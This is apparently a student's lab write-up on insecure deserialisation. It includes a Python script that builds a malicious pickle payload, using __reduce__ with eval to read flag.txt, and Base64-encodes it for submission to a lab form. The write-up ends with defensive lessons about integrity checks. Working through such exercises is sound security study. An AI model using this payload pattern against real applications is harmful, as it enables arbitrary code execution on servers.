# Software and Data Integrity Failures

## Objective

Generate an encoded Python pickle payload for the lab form, and understand why deserialising untrusted data is dangerous.

## Tools Used

- Python (`pickle` and `base64` modules)

## What I Did

1. I wrote a Python class named `Malicious` with a `__reduce__` method. The method returns a tuple of a callable and its arguments. In this code, the callable is `eval`, and the argument reads the contents of `flag.txt`:

```python
import pickle
import base64

class Malicious:
    def __reduce__(self):
        # Return a tuple: (callable, args)
        # This will execute: open('flag.txt').read()
        return (eval, ("open('flag.txt').read()",))

# Generate and encode the payload
payload = pickle.dumps(Malicious())
encoded = base64.b64encode(payload).decode()
print(encoded)

# Copy the output and paste it into the form
```

2. The script serialises the object with `pickle.dumps`, encodes the result with Base64, and prints it.
3. The printed output is copied and pasted into the lab form, as the code comment instructs.

![Python pickle payload code](../../assets/Pasted%20image%2020260823145257.png)

*Figure: The Python code that builds a malicious pickle object, encodes it in Base64, and prints it for the lab form.*

## Findings

- The `__reduce__` method controls what happens when the pickle data is loaded. Here, it runs `eval` on code that reads `flag.txt`.
- If an application unpickles data supplied by a user, the user's code can run on the server.
- Base64 encoding only hides the payload's appearance. It does not make the data safe.

## What I Learned

- Serialised data from an untrusted source must not be deserialised without integrity checks.
- Python pickle is unsafe for untrusted data because loading it can execute code.
- Integrity failures let attackers supply data that the application trusts and acts on.

## Conclusion

This exercise showed the risk of insecure deserialisation. Applications must verify the integrity of software and data before trusting them.
